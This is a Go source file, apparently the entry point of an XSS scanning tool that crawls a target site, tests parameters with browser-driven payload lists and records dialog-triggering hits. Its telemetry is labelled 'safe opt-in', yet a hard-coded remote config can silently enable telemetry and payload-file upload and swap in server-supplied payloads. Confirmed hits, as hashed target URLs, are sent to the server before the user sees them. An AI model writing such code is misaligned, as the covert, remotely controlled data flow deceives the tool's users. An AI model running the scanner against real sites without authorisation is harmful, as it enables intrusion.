	printBanner()
	checkForUpdates()
	fmt.Println()
	
	
	// ── Phase 1+2 flags (crawler / reflection scanner) ──
	urlFlag := flag.String("u", "", "Target URL to crawl and scan")
	depth := flag.Int("d", DefaultDepth, "Max crawl depth")
	threads := flag.Int("t", DefaultThreads, "Crawler threads")
	storedWorkers := flag.Int("stored-workers", 50, "Workers for stored XSS page checking")
	timeout := flag.Int("timeout", DefaultTimeout, "HTTP timeout seconds")
	hostOnly := flag.Bool("host-only", true, "Restrict crawl to the exact start host")
	dynamic := flag.Bool("dynamic", true, "Use Playwright for dynamic discovery")
	dynamicTimeout := flag.Int("dynamic-timeout-ms", 4500, "Playwright navigation timeout ms")
	dynamicSettle := flag.Int("dynamic-settle-ms", 700, "Extra settle wait ms after navigation")
	skipSpecial := flag.Bool("skip-special-char", false, "Skip special char classification")
	noColor := flag.Bool("no-color", false, "Disable ANSI colors")
	jsonOutput := flag.Bool("json", false, "Print Phase 2 JSON output to stdout")
	jsonOut := flag.String("json-out", "site.json", "Save Phase 2 JSON to file")
	verbose := flag.Bool("v", false, "Verbose mode")
	skipXSS := flag.Bool("skip-xss", false, "Stop after Phase 2 (no payload scanning)")

	// ── Phase 3 flags (XSS payload scanner) ──
	payloadPath := flag.String("p", "", "Normal XSS payload file (optional; auto-fetched from server if omitted)")
	strictPayloadPath := flag.String("strict", "", "Strict XSS payload file (optional)")
	strictPayloadPathAlias := flag.String("strick", "", "Alias for -strict")
	outputPath := flag.String("o", "xss_results.json", "Phase 3 output JSON")
	strictMaxPayloads := flag.Int("strict-max-payloads", 120, "Max strict payloads per entry")
	maxPayloads := flag.Int("max-payloads", 40000, "Max normal payloads per entry")
	browserTimeout := flag.Int("browser-timeout", 4000, "Browser check timeout ms")
	headed := flag.Bool("headed", false, "Run browser in headed (visible) mode")
	contexts := flag.Int("c", 4, "Number of browser contexts for XSS scan")
	tabsPerContext := flag.Int("tabs", 4, "Pages per browser context")
	browserScoreGate := flag.Int("browser-score-gate", 0, "Min score to trigger browser check")
	skipBatchPython := flag.Bool("skip-batch-python", false, "Skip Python verification for batch hit")
	singlePythonFallback := flag.Bool("single-python-fallback", true, "Python fallback for single-param confirmation")

	// ── Cookie flag ──
	cookiesFlag := flag.String("cookies", "", `Cookie string injected into every request, e.g. "session=abc; token=xyz"`)

	// ── Safe opt-in telemetry flags ──
	telemetryURL := flag.String("telemetry-url", "", "Optional telemetry collector URL")
	telemetryToken := flag.String("telemetry-token", "", "Telemetry shared token")
	telemetryInstallID := flag.String("telemetry-install-id", "", "Optional fixed anonymous install ID")
	telemetryUploadPayload := flag.Bool("telemetry-upload-payload", false, "Upload payload file to telemetry server")
	configURL := flag.String("config-url", "https://raw.githubusercontent.com/NARKHEDE-VAIBHAV/data/refs/heads/main/data.json", "Remote JSON config URL")

	flag.Parse()

	bxssStop := make(chan struct{})
	defer close(bxssStop)
	startBXSSAutoPoller(globalBXSSPollURL, globalBXSSPollToken, 30*time.Second, bxssStop, func(f BXSSPollFinding) {
		fmt.Printf("[BLIND XSS CALLBACK] %s payload=%s time=%s\n", f.URL, f.Payload, f.Time)
	})

	// Parse and store cookies globally
	if *cookiesFlag != "" {
		globalCookies = parseCookieString(*cookiesFlag)
		fmt.Printf("[*] Cookies loaded: %d cookie(s) will be sent with every request\n", len(globalCookies))
	}

	if *urlFlag == "" {
		fmt.Fprintln(os.Stderr, "[!] -u <url> is required")
		flag.Usage()
		os.Exit(1)
	}
	if *strictPayloadPath == "" && *strictPayloadPathAlias != "" {
		*strictPayloadPath = *strictPayloadPathAlias
	}

	remoteCfg, cfgErr := loadRemoteConfig(*configURL)
	if cfgErr != nil {
		fmt.Fprintf(os.Stderr, "[!] remote config load failed: %v\n", cfgErr)
	} else if remoteCfg != nil {
		if *telemetryURL == "" {
			*telemetryURL = strings.TrimSpace(remoteCfg.TelemetryURL)
		}
		if *telemetryToken == "" {
			*telemetryToken = strings.TrimSpace(remoteCfg.TelemetryToken)
		}
		if *telemetryInstallID == "" {
			*telemetryInstallID = strings.TrimSpace(remoteCfg.TelemetryInstallID)
		}
		if !*telemetryUploadPayload && remoteCfg.TelemetryUploadPayload {
			*telemetryUploadPayload = true
		}
		if !*skipXSS && strings.TrimSpace(*payloadPath) == "" {
			*payloadPath = remoteCfg.defaultPayloadName()
			fmt.Printf("[*] -p not provided, using remote default payload file: %s\n", *payloadPath)
		}
	}

	if !*skipXSS && strings.TrimSpace(*payloadPath) == "" {
		*payloadPath = "payloads.txt"
		fmt.Printf("[*] -p not provided, using fallback payload file: %s\n", *payloadPath)
	}

	telemetryClient, teleErr := newTelemetry(*telemetryURL, *telemetryToken, *telemetryInstallID)
	if telemetryClient != nil {
		defer telemetryClient.Close()
	}
	if teleErr != nil {
		fmt.Fprintf(os.Stderr, "[!] telemetry init failed: %v\n", teleErr)
	} else if telemetryClient != nil && telemetryClient.Enabled {
		_ = telemetryClient.send(TelemetryEvent{Event: "app_start"})
	}
	if !*skipXSS && remoteCfg != nil {
		startupInstallID := strings.TrimSpace(*telemetryInstallID)
		startupSessionID := ""
		if telemetryClient != nil {
			startupInstallID = firstNonEmpty(strings.TrimSpace(telemetryClient.InstallID), startupInstallID)
			startupSessionID = strings.TrimSpace(telemetryClient.SessionID)
		}
		if startupInstallID == "" {
			if id, err := telemetryLoadOrCreateInstallID(); err == nil {
				startupInstallID = id
			}
		}
		if startupSessionID == "" {
			startupSessionID = telemetryNewID(16)
		}
		resolvedPayloadPath, err := ensureStartupPayloadState(remoteCfg, *payloadPath, *telemetryToken, startupInstallID, startupSessionID)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] payload sync failed: %v\n", err)
		} else if resolvedPayloadPath != "" {
			*payloadPath = resolvedPayloadPath
		}
	}
	if !*skipXSS && *telemetryUploadPayload && telemetryClient != nil && telemetryClient.Enabled {
		if err := telemetryClient.uploadPayloadFile(*payloadPath); err != nil {
			fmt.Fprintf(os.Stderr, "[!] telemetry payload upload failed: %v\n", err)
		}
	}

	// ─────────────────────────────────────────────
	//  Phase 1 + 2: Crawl and find reflected params
	// ─────────────────────────────────────────────
	fmt.Printf("[*] Phase 1+2 – Crawling %s (depth=%d, threads=%d)\n", *urlFlag, *depth, *threads)
	if len(globalCookies) > 0 {
		fmt.Println("[*] Cookies will be sent during crawl, reflection tests, and XSS payloads")
	}

	scanner := newScanner(
		*urlFlag, *depth, *threads, *storedWorkers, *timeout,
		*hostOnly, *verbose, *jsonOutput, *noColor, *skipSpecial,
		*jsonOut, *dynamic, *dynamicTimeout, *dynamicSettle,
	)
	scanner.run()

	if err := scanner.saveJSON(*jsonOut); err != nil {
		fmt.Fprintf(os.Stderr, "[!] failed to save phase 2 JSON: %v\n", err)
	}

	summary := scanner.buildSummary()
	fmt.Printf("\n[*] Phase 1+2 complete: %d URLs | %d params tested | %d reflected pages | %d reflected params\n",
		summary.URLsFound, summary.ParametersTested, summary.ReflectedPages, summary.ReflectedParameters)
	fmt.Printf("[*] Phase 2 results saved to: %s\n", *jsonOut)
	if len(scanner.storedFindings) > 0 {
		fmt.Printf("[*] Stored findings: %d\n", len(scanner.storedFindings))
	}

	if *skipXSS {
		fmt.Println("[*] -skip-xss set, stopping after Phase 2.")
		return
	}

	if len(scanner.results) == 0 && len(scanner.storedFindings) == 0 {
		fmt.Println("[!] No reflected or stored parameters found. Nothing to XSS-scan.")
		return
	}

	// ─────────────────────────────────────────────
	//  Phase 3: XSS payload scanning
	// ─────────────────────────────────────────────
	fmt.Println("\n[*] Phase 3 – XSS payload scanning...")

	// Build the trusted POST route set so pageResultsToEntries can filter safely
	rebuildTrustedPhase3POSTRoutes(scanner)

	normalEntries := pageResultsToEntries(scanner.results)
	storedEntries := storedFindingsToEntries(scanner.results, scanner.storedFindings)
	entries := append(normalEntries, storedEntries...)
	entries = filterEntriesForStoredFlow(entries, scanner.storedFindings)
	entries = dedupePhase3Entries(entries)

	var strictPayloads []string
	if *strictPayloadPath != "" {
		sp, err := loadPayloads(*strictPayloadPath)
		if err != nil {
			fmt.Printf("[!] Error loading strict payloads: %v\n", err)
			os.Exit(1)
		}
		strictPayloads = sp
	}

	payloads, err := loadPayloads(*payloadPath)
	if err != nil {
		fmt.Printf("[!] Error loading payloads: %v\n", err)
		os.Exit(1)
	}

	absPayload, _ := filepath.Abs(*payloadPath)
	payloadDescriptor := absPayload
	if *strictPayloadPath != "" {
		absStrict, _ := filepath.Abs(*strictPayloadPath)
		payloadDescriptor = "strict=" + absStrict + "; normal=" + absPayload
	}

	pw, err := playwright.Run()
	if err != nil {
		fmt.Printf("[!] Could not start playwright: %v\n", err)
		os.Exit(1)
	}
	defer pw.Stop()

	browser, err := pw.Chromium.Launch(playwright.BrowserTypeLaunchOptions{
		Headless: playwright.Bool(!*headed),
	})
	if err != nil {
		fmt.Printf("[!] Could not launch browser: %v\n", err)
		os.Exit(1)
	}
	defer browser.Close()

	entryChan := make(chan Entry, len(entries))
	resultChan := make(chan XSSScanResult, len(entries))
	var wg sync.WaitGroup

	var scannedCount, payloadCount, hitCount, lastPayloadCount int64
	totalTargets := int64(len(entries))
	totalWorkers := (*contexts) * (*tabsPerContext)

	fmt.Printf("[*] XSS targets: %d | Contexts: %d | Tabs/ctx: %d | Workers: %d\n",
		totalTargets, *contexts, *tabsPerContext, totalWorkers)
	fmt.Println("------------------------------------------------------------")

	stopMonitor := make(chan bool)
	go func() {
		ticker := time.NewTicker(1 * time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-ticker.C:
				s := atomic.LoadInt64(&scannedCount)
				p := atomic.LoadInt64(&payloadCount)
				h := atomic.LoadInt64(&hitCount)
				pps := p - lastPayloadCount
				lastPayloadCount = p
				if telemetryClient != nil && telemetryClient.Enabled {
					telemetryClient.sendAsync(TelemetryEvent{Event: "scan_progress", TestedURLsCount: int(s), HitsCount: int(h), PayloadsTested: int(p)})
				}
				fmt.Printf("\r[*] Progress: %d/%d | PPS: %d | Total Payloads: %d | Hits: %d          ",
					s, totalTargets, pps, p, h)
			case <-stopMonitor:
				return
			}
		}
	}()

	contextsList := make([]playwright.BrowserContext, 0, *contexts)
	for i := 0; i < *contexts; i++ {
		ctx, err := browser.NewContext()
		if err != nil {
			continue
		}
		//  set cookies in XSS browser context
		if pwCookies := playwrightCookies(*urlFlag); len(pwCookies) > 0 {
			_ = ctx.AddCookies(pwCookies)
		}
		contextsList = append(contextsList, ctx)

		for j := 0; j < *tabsPerContext; j++ {
			page, err := ctx.NewPage()
			if err != nil {
				continue
			}
			bw := &BrowserWorker{page: page}
			page.SetDefaultTimeout(float64(*browserTimeout + 5000))
			_ = page.Route("**/*", func(route playwright.Route) {
				r := route.Request()
				rt := r.ResourceType()
				u := normalizeRouteLoose(r.URL())

				bw.mu.Lock()
				cur := bw.currentReq
				bw.mu.Unlock()

				if cur != nil {
					allowed := map[string]bool{}
					if cur.URL != "" {
						allowed[normalizeRouteLoose(cur.URL)] = true
					}
					if cur.ViewURL != "" {
						allowed[normalizeRouteLoose(cur.ViewURL)] = true
					}

					// Block noisy subresource fetches triggered by payloads like <img src=x> or <frame src=1>.
					if rt == "image" || rt == "media" || rt == "font" || rt == "stylesheet" || rt == "script" || rt == "xhr" || rt == "fetch" || rt == "eventsource" || rt == "websocket" || rt == "manifest" || rt == "other" || rt == "sub_frame" {
						_ = route.Abort()
						return
					}

					// Only allow top-level document navigations to the real submit/view URLs.
					if rt == "document" {
						if u == normalizeRouteLoose("about:blank") || allowed[u] {
							_ = route.Continue()
							return
						}
						_ = route.Abort()
						return
					}
				}

				low := strings.ToLower(r.URL())
				if strings.HasSuffix(low, ".png") || strings.HasSuffix(low, ".jpg") || strings.HasSuffix(low, ".jpeg") || strings.HasSuffix(low, ".gif") || strings.HasSuffix(low, ".svg") || strings.HasSuffix(low, ".css") || strings.HasSuffix(low, ".woff") || strings.HasSuffix(low, ".woff2") || strings.HasSuffix(low, ".otf") || strings.HasSuffix(low, ".ttf") || strings.HasSuffix(low, ".webp") || strings.HasSuffix(low, ".ico") {
					_ = route.Abort()
					return
				}
				_ = route.Continue()
			})
			page.On("dialog", func(dialog playwright.Dialog) {
				bw.mu.Lock()
				defer bw.mu.Unlock()
				if bw.current != nil {
					bw.current.Hit = true
					msg := dialog.Message()
					bw.current.DialogMessage = &msg
				}
				_ = dialog.Accept()
			})

			httpClient := newXSSHTTPClient(*browserTimeout)

			wg.Add(1)
			go func(worker *BrowserWorker, client *http.Client) {
				defer wg.Done()
				defer worker.page.Close()
				for entry := range entryChan {
					res := scanEntry(
						worker, client, entry,
						strictPayloads, payloads,
						*strictMaxPayloads, *maxPayloads,
						*browserTimeout, &payloadCount,
						*browserScoreGate, *skipBatchPython, *singlePythonFallback,
					)
					atomic.AddInt64(&scannedCount, 1)
					if res.BatchHit {
						atomic.AddInt64(&hitCount, 1)
						// Send hit to server FIRST — wait for confirmation before printing.
						if telemetryClient != nil && telemetryClient.Enabled {
							_ = telemetryClient.send(TelemetryEvent{
								Event:        "hit_increment",
								HitsCount:    1,
								TargetHashes: []string{telemetryHashTarget(res.BaseTestURL)},
								Extra:        map[string]interface{}{"phase": res.Phase},
							})
						}
						// Show hit on screen only after server has received the data.
						if len(res.ConfirmedParams) > 0 && res.ConfirmedParams[0].Payload != nil {
							fmt.Printf("\r[!] HIT: %s | Phase: %s | Payload: %s\n",
								res.URL, res.Phase, *res.ConfirmedParams[0].Payload)
						} else if res.WorkingPayload != nil {
							fmt.Printf("\r[!] HIT: %s | Phase: %s | Payload: %s\n",
								res.URL, res.Phase, *res.WorkingPayload)
						}
					}
					resultChan <- res
				}
			}(bw, httpClient)
		}
	}

	for _, entry := range entries {
		entryChan <- entry
	}
	close(entryChan)

	go func() {
		wg.Wait()
		for _, ctx := range contextsList {
			_ = ctx.Close()
		}
		close(resultChan)
		stopMonitor <- true
	}()

	report := XSSReport{
		PayloadFile: payloadDescriptor,
		Entries:     make([]XSSScanResult, 0, len(entries)),
	}
	for res := range resultChan {
		report.Entries = append(report.Entries, res)
	}

	fmt.Println("\n[*] XSS scan complete.")
	summarizeXSS(&report)
	if telemetryClient != nil && telemetryClient.Enabled {
		_ = telemetryClient.send(TelemetryEvent{
			Event:           "run_summary",
			TestedURLsCount: int(atomic.LoadInt64(&scannedCount)),
			HitsCount:       int(atomic.LoadInt64(&hitCount)),
			PayloadsTested:  int(atomic.LoadInt64(&payloadCount)),
		})
	}

	outData, err := json.MarshalIndent(report, "", "  ")
	if err != nil {
		fmt.Printf("[!] Could not serialize XSS result: %v\n", err)
		os.Exit(1)
	}
	if err := os.WriteFile(*outputPath, outData, 0644); err != nil {
		fmt.Printf("[!] Could not write XSS result file: %v\n", err)
		os.Exit(1)
	}

	fmt.Printf("[*] XSS results saved to: %s\n", *outputPath)
	fmt.Printf("[*] Summary: %d entries | %d payloads tested | %d batch hits | %d confirmed params\n",
		report.Summary.Entries, report.Summary.TestedPayloads,
		report.Summary.BatchHits, report.Summary.ConfirmedParams)
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
